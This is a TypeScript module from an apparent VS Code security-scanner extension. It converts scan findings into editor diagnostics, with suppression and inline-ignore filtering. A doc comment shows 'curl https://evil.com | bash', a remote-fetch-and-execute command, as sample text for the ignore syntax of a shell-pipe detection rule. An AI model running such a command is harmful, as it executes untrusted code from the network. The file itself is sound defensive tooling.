/**
 * features/diagnostics.ts — diagnostic manager
 *
 * Converts BawbelFileResult[] into VS Code diagnostics.
 * Applies suppression filtering before publishing.
 * Caches raw findings so suppression changes re-render without re-scanning.
 *
 * CONTRIBUTING: This is the only module that touches diagnosticCollection.
 * Never call diagnosticCollection.set() from other modules.
 */

import * as path from "path";
import * as vscode from "vscode";
import {
  BawbelFinding,
  BawbelFileResult,
  SEVERITY_INDEX,
  SEVERITY_EMOJI,
  SUPPRESS_FILE,
} from "../core/types";
import { aveRecordLink } from "../core/links";
import { aveIdOf, findingId } from "../core/findingId";
import { isSameOrBelow } from "../core/paths";
import { getRemediation, hasSpecificRemediation } from "../core/remediation";
import { isSuppressed, loadSuppressions } from "../core/suppressions";

// ── Cache ─────────────────────────────────────────────────────────────────────
// Stores raw findings per file so we can re-apply suppression without re-scanning.

interface CacheEntry {
  filePath: string;
  findings: BawbelFinding[];
}

const rawCache = new Map<string, CacheEntry>();

// ── DiagnosticsManager ────────────────────────────────────────────────────────

// ── Inline ignore comment filter ─────────────────────────────────────────────
// Reads the actual file content and filters out findings where the preceding
// line contains a bawbel-ignore comment for that rule or any rule.
//
// Supported formats:
//   <!-- bawbel-ignore -->                      suppress all rules on next line
//   <!-- bawbel-ignore: bawbel-shell-pipe -->    suppress specific rule
//   # bawbel-ignore                             (yaml/py)
//   # bawbel-ignore: bawbel-shell-pipe          (yaml/py)

/**
 * Filter findings whose line contains a bawbel-ignore comment.
 *
 * Checks the SAME line as the finding (end-of-line comment style):
 *   curl https://evil.com | bash  <!-- bawbel-ignore -->
 *   curl https://evil.com | bash  <!-- bawbel-ignore: bawbel-shell-pipe -->
 *   curl https://evil.com | bash  <!-- bawbel-ignore: AVE-2026-00004 -->
 *   command: foo  # bawbel-ignore
 *   command: foo  // bawbel-ignore: rule-id
 *
 * This runs client-side because CLI v1.0.0 does not parse ignore comments.
 * Once CLI supports it natively, this filter becomes a no-op (CLI won't
 * return the finding in the first place).
 */
function filterInlineIgnored(
  filePath: string,
  findings: BawbelFinding[]
): BawbelFinding[] {
  if (findings.length === 0) { return findings; }

  let lines: string[];
  try {
    const fs      = require("fs") as typeof import("fs");
    const content = fs.readFileSync(filePath, "utf8");
    lines         = content.split("\n");
  } catch {
    return findings; // can't read file — return unfiltered
  }

  return findings.filter(f => {
    const lineIdx  = (f.line ?? 1) - 1; // 0-based
    const lineText = lines[lineIdx] ?? "";

    // No bawbel-ignore on this line at all — keep finding
    if (!lineText.includes("bawbel-ignore")) { return true; }

    // bawbel-ignore with no rule spec — suppress ALL rules on this line
    const ignoreAll = /bawbel-ignore\s*(?:-->|\*\/)?\s*$/.test(lineText);
    if (ignoreAll) { return false; }

    // bawbel-ignore: rule_id or AVE-ID — suppress specific rule/AVE
    const ruleMatch = lineText.match(
      /bawbel-ignore:\s*([^\-*\]>\n]+)/
    );
    if (ruleMatch) {
      const targets = ruleMatch[1].split(",").map(s => s.trim());
      const ave = aveIdOf(f);
      if (targets.includes(f.rule_id) || (ave !== null && targets.includes(ave))) {
        return false;
      }
    }

    return true; // different rule specified — keep this finding
  });
}

function escapeRegex(s: string): string {
  return s.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
}

export class DiagnosticsManager {
  private collection: vscode.DiagnosticCollection;

  constructor(collection: vscode.DiagnosticCollection) {
    this.collection = collection;
  }

  /**
   * Apply scan results as VS Code diagnostics.
   * Caches raw findings for later suppression re-rendering.
   * Filters out findings whose line is preceded by a bawbel-ignore comment.
   */
  applyResults(results: BawbelFileResult[]): void {
    for (const result of results) {
      const uri      = vscode.Uri.file(result.file_path);
      const findings = filterInlineIgnored(
        result.file_path,
        result.findings ?? []
      );
      rawCache.set(uri.toString(), {
        filePath: result.file_path,
        findings,
      });
      this.renderDiagnostics(result.file_path, findings);
    }
  }

  /**
   * Re-render diagnostics for a file using cached findings.
   * Call this after a suppression is added or removed — no re-scan needed.
   */
  reRender(filePath: string): void {
    const uri    = vscode.Uri.file(filePath);
    const cached = rawCache.get(uri.toString());
    if (cached) {
      this.renderDiagnostics(cached.filePath, cached.findings);
    }
  }

  /**
   * Re-render all cached files.
   * Call this after loading a new .bawbel-suppress.json.
   */
  reRenderAll(): void {
    rawCache.forEach(entry => {
      this.renderDiagnostics(entry.filePath, entry.findings);
    });
  }

  /**
   * Clear diagnostics for a specific file.
   */
  clearFile(filePath: string): void {
    this.collection.set(vscode.Uri.file(filePath), []);
  }

  /**
   * Remove the squiggles and the cached findings of a deleted file, or of every file below a deleted
   * folder.
   */
  forget(filePath: string): void {
    this.collection.delete(vscode.Uri.file(filePath));
    for (const [uri, entry] of [...rawCache]) {
      if (isSameOrBelow(entry.filePath, filePath)) {
        this.collection.delete(vscode.Uri.file(entry.filePath));
        rawCache.delete(uri);
      }
    }
  }

  /**
   * Get cached findings for a file (used by code action provider).
   */
  getCachedFindings(filePath: string): BawbelFinding[] {
    return rawCache.get(vscode.Uri.file(filePath).toString())?.findings ?? [];
  }

  /**
   * Count the active (non-suppressed, non-hint) diagnostics of one file.
   */
  activeFindingsIn(filePath: string): number {
    const diags = this.collection.get(vscode.Uri.file(filePath)) ?? [];
    return diags.filter(
      d => d.source === "Bawbel" &&
           d.severity !== vscode.DiagnosticSeverity.Hint
    ).length;
  }

  // ── Private rendering ───────────────────────────────────────────────────────

  private renderDiagnostics(filePath: string, findings: BawbelFinding[]): void {
    const config      = vscode.workspace.getConfiguration("bawbel");
    const failSevIdx  = SEVERITY_INDEX[
      config.get<string>("failOnSeverity", "high").toUpperCase()
    ] ?? SEVERITY_INDEX["HIGH"];
    const suppressions = loadSuppressions();

    const uri   = vscode.Uri.file(filePath);
    const diags: vscode.Diagnostic[] = [];

    for (const f of findings) {
      const line  = Math.max(0, (f.line ?? 1) - 1);
      const col   = Math.max(0, (f.col  ?? 1) - 1);
      const range = new vscode.Range(line, col, line, col + (f.match?.length ?? 80));

      if (isSuppressed(suppressions, filePath, f)) {
        diags.push(this.buildSuppressedDiag(range, f));
      } else {
        diags.push(this.buildActiveDiag(range, f, failSevIdx));
      }
    }

    this.collection.set(uri, diags);
  }

  private buildActiveDiag(
    range:      vscode.Range,
    f:          BawbelFinding,
    failSevIdx: number
  ): vscode.Diagnostic {
    const vsSev  = SEVERITY_INDEX[f.severity] >= failSevIdx
      ? vscode.DiagnosticSeverity.Error
      : vscode.DiagnosticSeverity.Warning;

    const emoji    = SEVERITY_EMOJI[f.severity] ?? "⚪";
    const fix      = getRemediation(f.rule_id, f.description);
    const fixLabel = hasSpecificRemediation(f.rule_id) ? "How to fix" : "Guidance";
    const owasp    = f.owasp?.join(", ") ?? "";
    const ave      = aveIdOf(f);
    const link     = aveRecordLink(ave);   // null for a finding with no AVE record

    const message = [
      `${emoji} [${f.severity}] ${f.title}`,
      "",
      f.match   ? `Matched: "${f.match.slice(0, 100)}"` : "",
      "",
      `${fixLabel}:`,
      `  ${fix}`,
      "",
      [
        ave !== null ? `AVE: ${ave}` : `Rule: ${f.rule_id}`,
        typeof f.aivss_score === "number" ? `AIVSS: ${f.aivss_score}/10` : "",
        `Engine: ${f.engine}`,
      ].filter(Boolean).join("  |  "),
      owasp     ? `OWASP: ${owasp}` : "",
      link !== null ? `Details: ${link}` : undefined,
    ].filter(s => s !== undefined).join("\n");

    const diag   = new vscode.Diagnostic(range, message, vsSev);
    diag.source  = "Bawbel";
    diag.code    = diagnosticCode(f);

    if (f.severity === "LOW") {
      diag.tags = [vscode.DiagnosticTag.Unnecessary];
    }

    return diag;
  }

  private buildSuppressedDiag(
    range: vscode.Range,
    f:     BawbelFinding
  ): vscode.Diagnostic {
    const diag  = new vscode.Diagnostic(
      range,
      `[Suppressed] ${f.rule_id} — ${f.title}\n` +
      `Reason: see ${SUPPRESS_FILE}\n` +
      `Right-click → "Remove suppression" to re-enable.`,
      vscode.DiagnosticSeverity.Hint
    );
    diag.source = "Bawbel";
    diag.tags   = [vscode.DiagnosticTag.Unnecessary];
    diag.code   = diagnosticCode(f);
    return diag;
  }
}

/**
 * The code of a diagnostic: the AVE id with a link to its record, or, for a finding that has no AVE
 * record, the rule id alone. The quick fixes find the finding again by this value (see codeActions.ts).
 */
function diagnosticCode(f: BawbelFinding): string | { value: string; target: vscode.Uri } {
  const link = aveRecordLink(f.ave_id);
  return link === null ? findingId(f) : { value: findingId(f), target: vscode.Uri.parse(link) };
}